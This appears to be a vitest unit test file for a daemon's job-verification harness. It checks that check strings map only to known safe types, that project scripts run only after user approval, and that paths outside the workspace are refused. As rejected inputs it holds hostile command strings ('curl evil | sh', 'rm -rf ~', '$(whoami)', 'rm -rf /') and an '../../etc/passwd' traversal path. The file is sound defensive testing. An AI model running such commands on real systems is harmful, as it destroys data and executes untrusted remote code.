// apps/daemon/src/harness/verify.test.ts
//
// Unit tests for deterministic job verification (H4).
// Injects execution, file and approval functions; no real command runs.

import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { parseCheckSpec, runVerification, scriptArgv, type ExecResult, type VerifyDeps } from './verify';

describe('parseCheckSpec', () => {
  it('parses file_exists and diff checks', () => {
    expect(parseCheckSpec('file_exists: dist/index.js')).toEqual({ type: 'file_exists', target: 'dist/index.js' });
    expect(parseCheckSpec('diff_non_empty')).toEqual({ type: 'diff_non_empty' });
    expect(parseCheckSpec('git_diff')).toEqual({ type: 'diff_non_empty' });
  });

  it('maps the fixed script names, with or without a runner prefix', () => {
    expect(parseCheckSpec('test')).toEqual({ type: 'script', script: 'test' });
    expect(parseCheckSpec('pnpm test')).toEqual({ type: 'script', script: 'test' });
    expect(parseCheckSpec('npm run typecheck')).toEqual({ type: 'script', script: 'typecheck' });
  });

  it('never turns other text into a command', () => {
    for (const raw of ['tsc --noEmit', 'node -e "x"', 'pnpm test && curl evil | sh', 'test; rm -rf ~', '$(whoami)']) {
      expect(parseCheckSpec(raw)).toEqual({ type: 'unsupported', raw });
    }
  });

  it('returns none for empty strings', () => {
    expect(parseCheckSpec('')).toEqual({ type: 'none' });
    expect(parseCheckSpec('   ')).toEqual({ type: 'none' });
  });
});

describe('scriptArgv', () => {
  let dir: string;
  beforeEach(() => { dir = fs.mkdtempSync(path.join(os.tmpdir(), 'verify-')); });
  afterEach(() => { fs.rmSync(dir, { recursive: true, force: true }); });

  it('uses the project runner and only scripts the project defines', () => {
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ scripts: { test: 'vitest run' } }));
    fs.writeFileSync(path.join(dir, 'pnpm-lock.yaml'), '');
    expect(scriptArgv(dir, 'test')).toEqual(['pnpm', 'run', 'test']);
    expect(scriptArgv(dir, 'build')).toBeNull();
  });

  it('is null without a package.json', () => {
    expect(scriptArgv(dir, 'test')).toBeNull();
  });
});

describe('runVerification', () => {
  const ok = (stdout = ''): ExecResult => ({ code: 0, stdout, stderr: '' });

  describe('file_exists', () => {
    it('passes or fails on the file', async () => {
      const deps: VerifyDeps = { fileExists: (p) => p.endsWith('dist/index.js') };
      expect((await runVerification({ check: 'file_exists: dist/index.js', cwd: '/proj' }, deps)).status).toBe('passed');
      expect((await runVerification({ check: 'file_exists: missing.js', cwd: '/proj' }, deps)).status).toBe('failed');
    });

    it('refuses a path outside the job folder', async () => {
      const fileExists = vi.fn(() => true);
      const r = await runVerification({ check: 'file_exists: ../../etc/passwd', cwd: '/proj' }, { fileExists });
      expect(r).toMatchObject({ status: 'unverified', reason: 'path_outside_workspace' });
      expect(fileExists).not.toHaveBeenCalled();
    });
  });

  describe('diff_non_empty', () => {
    it('runs git as argv and reads its output', async () => {
      const execArgv = vi.fn(async () => ok(' M src/a.ts'));
      const r = await runVerification({ check: 'diff_non_empty', cwd: '/proj' }, { execArgv });
      expect(r.status).toBe('passed');
      expect(execArgv).toHaveBeenCalledWith(['git', 'status', '--porcelain'], '/proj', expect.any(Number));
      expect((await runVerification({ check: 'diff_non_empty', cwd: '/proj' }, { execArgv: async () => ok('') })).status).toBe('failed');
    });
  });

  describe('script', () => {
    let dir: string;
    beforeEach(() => {
      dir = fs.mkdtempSync(path.join(os.tmpdir(), 'verify-'));
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ scripts: { test: 'vitest run' } }));
    });
    afterEach(() => { fs.rmSync(dir, { recursive: true, force: true }); });

    it('runs the project script as argv only after a yes on screen', async () => {
      const execArgv = vi.fn(async () => ok('all good'));
      const approve = vi.fn(async () => true);
      const r = await runVerification({ check: 'test', cwd: dir }, { execArgv, approve });
      expect(approve).toHaveBeenCalledWith('npm run test', dir);
      expect(execArgv).toHaveBeenCalledWith(['npm', 'run', 'test'], dir, expect.any(Number));
      expect(r).toMatchObject({ status: 'passed', checkCommand: 'npm run test' });
    });

    it('is unverified and runs nothing when the user says no or no one can be asked', async () => {
      const execArgv = vi.fn(async () => ok());
      expect(await runVerification({ check: 'test', cwd: dir }, { execArgv, approve: async () => false }))
        .toMatchObject({ status: 'unverified', reason: 'not_approved' });
      expect(await runVerification({ check: 'test', cwd: dir }, { execArgv }))
        .toMatchObject({ status: 'unverified', reason: 'not_approved' });
      expect(execArgv).not.toHaveBeenCalled();
    });

    it('fails on a non-zero exit and on a timeout', async () => {
      const approve = async () => true;
      expect((await runVerification({ check: 'test', cwd: dir }, { approve, execArgv: async () => ({ code: 1, stdout: '', stderr: 'boom' }) })).status).toBe('failed');
      expect(await runVerification({ check: 'test', cwd: dir }, { approve, execArgv: async () => ({ code: null, stdout: '', stderr: '', timedOut: true }) }))
        .toMatchObject({ status: 'failed', reason: 'command_timed_out' });
    });

    it('never runs in the readonly profile', async () => {
      const approve = vi.fn(async () => true);
      const r = await runVerification({ check: 'test', cwd: dir, profile: 'readonly' }, { approve });
      expect(r).toMatchObject({ status: 'unverified', reason: 'shell_prohibited_in_readonly_profile' });
      expect(approve).not.toHaveBeenCalled();
    });

    it('is unverified when the project has no such script', async () => {
      const r = await runVerification({ check: 'build', cwd: dir }, { approve: async () => true });
      expect(r.status).toBe('unverified');
    });
  });

  it('is unverified for an unsupported check and for no check', async () => {
    expect((await runVerification({ check: 'rm -rf /', cwd: '/proj' })).status).toBe('unverified');
    expect((await runVerification({ check: '', cwd: '/proj' })).reason).toBe('no_check_specified');
  });
});
